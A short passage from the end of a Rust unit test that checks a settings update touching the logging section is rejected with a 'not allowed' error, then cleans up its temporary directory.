        let err = update_settings(&app, &json!({"patch": {"logging": {}}})).unwrap_err();
        assert!(err.contains("不允许"), "{err}");

        drop(app);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
